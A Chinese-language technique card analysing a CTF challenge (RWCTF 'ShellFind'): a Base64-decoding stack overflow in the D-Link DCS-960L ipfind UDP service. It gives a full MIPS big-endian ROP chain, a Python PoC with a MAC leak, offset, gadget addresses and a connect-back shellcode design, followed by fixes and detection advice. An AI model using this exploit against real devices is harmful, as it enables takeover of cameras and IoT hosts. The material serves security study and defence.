---
id: binary-pwn-stack-ipfind-dcs960l-fivi-base64-mipseb-ret2shellcode
title: D-Link DCS-960L ipfind UDP 服务的 FIVI 协议 Base64 解码栈溢出：mipseb ROP 写 net_get_dns 函数指针跳栈上 shellcode
type: scenario
domain: binary
path: binary/pwn/stack
technique: ipfind-fivi-base64-stack-overflow-mipseb-rop-ret2shellcode
aliases:
- ShellFind
- RWCTF 5th ShellFind
- D-Link DCS-960L ipfind
- FIVI 协议栈溢出
- Base64decs 栈溢出
- mipseb ret2shellcode
- net_get_dns 函数指针
tags:
- pwn
- mips
- mips-eb
- stack-overflow
- base64
- ret2shellcode
- rop
- gp-register
- iot
- dlink
- firmware
- udp
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V738
  verified_at: '2026-11-14T07:55:34+08:00'
  notes: 已对照原文全文与 2 张图片核对：Bindiff 显示 sub_40172C（0x401CA4 块附近）在 secondary 被 NOP patch；FIVI 协议 p1/p2 字段、Base64decs(payload+0x5D) 解码进 256 字节 v7、偏移 588、gp=0x41B030（按 strcmp 的 -0x7F9C 偏移算出）、0x4020A4/0x401F98/my_puts/0x400C9C/0x400F28(sw v0,0xD(s0) 写 0x413200)/0x4027C8 jalr t9 链与 exp 完全一致；img02 显示 shellcode 区插入 b loc_7FA87E44 且 t9=栈地址。修正：shellcode 的 execve argv 按原文改为 {"/bin/busybox","sh",NULL}（原文 argv[0] 为 busybox 自身路径）。与 dir505 my_cgi 溢出、fp/a2 gadget 卡非同链，dedup 成立；引用卡均存在。原文未显式标注受影响固件版本，未 set-versions。未执行 PoC。
---

## 一句话结论

D-Link DCS-960L 的 `ipfind` UDP 服务（62720 端口）按自定义 `FIVI` 协议处理报文，`v7=2` 分支把 `payload+0x5D` 之后的字段交给 `Base64decs()` 解码进 256 字节栈缓冲区且不校验长度，形成 mipseb 栈溢出；固件无 PIE/NX，偏移 588 控制 `$ra` 后，用 ROP 把栈地址写进全局 `net_get_dns` 函数指针（0x413200）、恢复 `$gp`，再经 `lw $t9,($s0); jalr $t9` 跳到栈上 udp bind shell 的 shellcode，最终拿到设备 shell。

## 原理

- **目标定位（固件 diff）**：题目只给固件。解包后识别出设备为 D-Link DCS-960L，从官网下载最新固件做目录级 diff，发现 `usr/sbin/ipfind` 有差异；Bindiff 对比显示 `0x401CA4` 附近（属于 `sub_40172C`）被手工 patch 过，而 `ipfind` 正是 62720 端口的 UDP 服务，从而锁定目标二进制（方法与本库固件双版本 diff 卡一致）。
- **协议入口**：`recvfrom(server_sockfd, user_data, 0x800, ...)` 收包后按固定偏移做字节序交换，并用魔数与字段筛选分支：
  - `v7==1`：`user_data[0:4] == "FIVI"`、`user_data[8]==0x0A`、`user_data[9..10]` 交换后为 1、`user_data[17..22] == 0xFF*6`、`user_data[23..24]==0`、`user_data[25]==0` 时进入 `sub_40172C`，返回设备信息（响应长度 0x21D，MAC 位于响应偏移 `0x11..0x16`），攻击者可据此拿到设备 MAC。
  - `v7==2`：要求 `user_data[17..22]` 与设备 MAC 相同、`user_data[25]==0x8E`，进入 `sub_4013F4 → sub_400F50(payload+0x1D, payload+0x5D)`。
- **漏洞根因**：`sub_400F50` 定义 `char v6[256]; char v7[256]; char v8[256]; char v9[68];`，先 `Base64decs(a1, v6)`、再 `Base64decs(a2, v7)`，两个解码函数都不接收目标缓冲区长度；`a2 = payload+0x5D` 完全由攻击者控制，超长 Base64 解码结果直接压垮 `v7` 及其后的栈帧、保存寄存器和 `$ra`，造成栈溢出。后续的 `cfgRead/usrGetGroup/usrGetPass/strcmp` 只是凭据校验逻辑，不影响溢出触发。
- **利用前提**：该 mipseb（32 位大端）二进制无 PIE、无 NX、无 canary（原文 exp 直接使用固定地址），因此可 ret2shellcode；难点在于**拿栈地址**与 MIPS 的 **`$gp` 全局指针**。
- **栈地址获取与函数指针写入**：ROP 先跳到 `0x4020A4`，该块 `lw $gp,0x18($sp)` 后 `close`，随后 `loc_4020B4` 从栈恢复 `$ra/$s1/$s0`；再借 `0x401F98` 调用 `my_puts`，`my_puts` 的变参处理会把一个**栈指针**写到 `sp+8` 的位置（`v0=sp+0x14; sw v0, sp+8`）。把 `s0` 设为 `0x413200-0xD`，经 `0x400F28` 的 `sw $v0, 0xD($s0)`，这个栈地址就被写进全局函数指针槽 `net_get_dns`（0x413200）。
- **恢复 gp 后跳 shellcode**：MIPS 的 `$gp` 用于定位静态数据区，ROP 中调用库/程序函数前必须恢复正确值；原文按 `strcmp` 的 `-0x7F9C` 偏移算出 `$gp = 0x41B030`，用 `0x400C9C : lw $gp,0x10($sp); lw $ra,0x1c($sp); jr $ra; addiu $sp,0x20` 恢复。最后令 `s0=0x413200`、跳 `0x4027C8`：`lw $t9,0($s0)` 取回刚写入的栈地址，`loc_4027C0` 的 `jalr $t9` 即调用栈上 shellcode。
- **shellcode**：udp bind shell——用全局 `server_sockfd` 作为 fd 调 `connect` 回连攻击者地址，循环 `dup2` 绑定 0/1/2，`execve("/bin/busybox", {"/bin/busybox","sh",NULL}, NULL)`；原文调试时直接跳 shellcode 失败，在 shellcode 前部插入一条 `b` 跳转指令修正落点后成功。
- **替代利用**：程序无保护，除 ret2shellcode 外也可走 ROP 控制第一个参数后调用 `system` 等路径；本卡只覆盖原文验证过的链条。

## 触发条件

- 目标设备运行受影响固件的 `ipfind`，UDP 62720 可达，且服务绑定在有效网卡上（模拟环境需把 `ipfind eth0` 而不是 `br0` 重新拉起）。
- 二进制为 mipseb、无 PIE/NX/canary，固定基址与 gadget 可用（示例固件满足；不同固件版本地址会变）。
- 能先获取设备 MAC：`v7=1` 信息请求的响应在 `0x11` 处回显 MAC，或用同一网段嗅探/已知 MAC。
- 目标允许接收较大 UDP 报文（溢出 payload 经 Base64 编码，报文长度大于 0x5D + 编码后的溢出数据）。

## 利用步骤

1. 解包固件，与官方新版本 diff + Bindiff 定位被 patch 的 `ipfind` 及 `sub_40172C`/`sub_400F50` 调用链。
2. 构造 `p1` 信息请求：`b"FIVI" + b"\x00"*4 + b"\n" + b"\x01\x00" + b"\x00"*6 + b"\xff"*6 + b"\x00\x00" + b"\x00"`，发往 UDP 62720；从长度 0x21D 的响应 `[0x11:0x17]` 取 MAC。
3. 构造溢出报文 `p2`：`b"FIVI" + b"\x00"*4 + b"\n" + b"\x02\x00" + b"\x00"*6 + mac + b"\x00\x00" + b"\x8E"`，用 `\x00` 补齐到 0x5D，再拼接 `base64.b64encode(p3)`，其中 `p3` 为溢出内容。
4. 用 800 字节循环 pattern 定位 `$ra` 偏移：原文 `$ra` 被覆盖为 `0x41743641`，pattern 匹配得偏移 588。
5. 在 `p3` 中按 588 字节填充 + 原文 ROP 链布局：`0x4020A4`（恢复 gp/进入 `loc_4020B4`）→ `0x401F98`（my_puts 留栈地址）→ 控制 `s0=0x413200-0xD` 与 ra=`0x400C9C`（恢复 gp）→ `0x400F28`（把栈地址写入 `net_get_dns`）→ `s0=0x413200`、ra=`0x4027C8`（`jalr $t9` 跳栈地址）→ 栈上 shellcode。
6. shellcode 前放 `b` 跳转修正落点，后接 udp bind shell；发送 `p2` 后在攻击机监听回连端口，得到设备 shell。
7. 若在 qemu 中调试：用 qemu-system-mips malta 启动 debian qcow2，TAP 组网后 chroot 进固件、执行 `/etc/rc.d/rcS`，kill 掉 `br0` 上的 ipfind 后用 `ipfind eth0 &` 重启，`gdbserver :6666 --attach <pid>` 远程调试。

## PoC

```python
import socket, base64, struct

ip, port = "192.168.10.200", 62720
r = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

# 1) v7=1 信息请求，泄露 MAC
p1  = b'FIVI' + b'\x00'*4 + b'\n' + b'\x01\x00'
p1 += b'\x00'*6 + b'\xff'*6 + b'\x00\x00' + b'\x00'
r.sendto(p1, (ip, port))
data, _ = r.recvfrom(1024)
mac = data[0x11:0x17]                      # 响应长度 0x21D 时有效

# 2) v7=2 溢出报文；a2 = payload+0x5D -> Base64decs 写入 256 字节栈缓冲区
p2  = b'FIVI' + b'\x00'*4 + b'\n' + b'\x02\x00'
p2 += b'\x00'*6 + mac + b'\x00\x00' + b'\x8E'
p2  = p2.ljust(0x5D, b'\x00')

p3  = b'\x00' * 588
p3 += struct.pack('>I', 0x004020A4)   # lw gp,0x18(sp) ... loc_4020B4 恢复 ra/s1/s0
p3 += b'\x00'*0x18 + struct.pack('>I', 0x41B030)   # gp
p3 += b'\x00'*0x68 + struct.pack('>I', 0x00401F98) # jal my_puts（把栈指针留在栈上）
p3 += b'\x00'*0x10 + struct.pack('>I', 0x10000030) # b 跳过修正（原文调试加入）
p3 += b'\x00'*0x68 + struct.pack('>I', 0x00413200 - 0xd)  # s0 -> net_get_dns - 0xd
p3 += b'\x00'*4 + struct.pack('>I', 0x00400C9C)   # 0x400C9C: lw gp,0x10(sp); lw ra,0x1c(sp); jr ra
p3 += b'\x00'*0x10 + struct.pack('>I', 0x41B030) + b'\x00'*8 + struct.pack('>I', 0x00400F28)
p3 += b'\x00'*0x20 + struct.pack('>I', 0x00413200) # s0 = net_get_dns
p3 += struct.pack('>I', 0x004027C8)                # lw t9,(s0); jalr t9 -> 栈上 shellcode
p3 += b'\x00'*0x20 + shellcode                     # udp_bind_shell: connect/dup2/execve busybox

r.sendto(p2 + base64.b64encode(p3), (ip, port))
```

关键常量：`$ra` 偏移 588；`$gp=0x41B030`；`net_get_dns` 槽 0x413200；gadget `0x4020A4`、`0x400C9C`、`0x400F28`、`0x4027C8` 均来自示例固件，换固件必须重新计算。shellcode 字节序列见原文（`connect` → `dup2` 循环 → `execve("/bin/busybox", {"/bin/busybox","sh",NULL})`）。

## 变体与关联

- **固件 diff 定位漏洞**：见 [[code-analysis-vuln-discovery-firmware-binary-diff-upstream-source-correlate]]，本案例是「官方新版与赛题固件 bindiff → 锁定被 patch 函数」的同类应用。
- **MIPS shellcode 执行细节**：栈上 shellcode 可能遇到 I/D cache 不一致，需 sleep/cacheflush；本案例通过调整跳转落点解决，通用讨论见 [[binary-pwn-rop-mips32-shellcode-cache-coherence-sleep]]。
- **MIPS 其它栈溢出链**：[[binary-pwn-stack-mips-stack-leak-length-tamper-ret2shellcode]]（泄露栈地址 + 长度篡改）、[[binary-pwn-stack-dir505-my-cgi-content-length-overflow-mipseb-rop]]（mipseb ROP 调 system）。
- **固件模拟环境**：qemu-system-mips malta + debian qcow2 + TAP + chroot + `rcS` + gdbserver attach，与 [[code-analysis-reverse-firmware-qemu-system-mips-tap-chroot-soreuseport-patch-dhcp6c]]、[[code-analysis-reverse-firmware-ruijie-ew-ex-qemu-mipsel-gdbserver-attach]] 同类。
- **变体（利用路径）**：无保护二进制也可 ROP 控制参数调 `system`/`execve`；若 NX 开启则改为纯 ROP 或 mprotect 类链。
- **边界**：固定地址依赖无 PIE 的特定固件；开启 ASLR/NX 的新固件不适用；MAC 不匹配或服务绑定错误网卡时无法进入溢出分支。

## 检测与防御

- **修复**：给 `Base64decs` 增加输出缓冲区长度参数并在解码前校验；对 `FIVI` 报文字段长度做严格上限检查；服务以最小权限运行、不再以 root 监听。
- **加固**：为二进制启用 PIE/NX/Stack Canary 与 ASLR；关闭或限制 `ipfind` 等发现类 UDP 服务，仅在受信二层网络内启用。
- **检测**：UDP 62720 出现长度异常（远大于正常请求）、`FIVI` 魔数后 `v7=2` 且字段含超长 Base64；设备侧进程崩溃/重启记录；网络侧对同一主机短时间内多次大 UDP 包与随后外联连接告警。
- **运维**：及时升级厂商修复固件；把摄像头/IoT 设备隔离到独立 VLAN，禁止从互联网直连设备管理/发现端口。
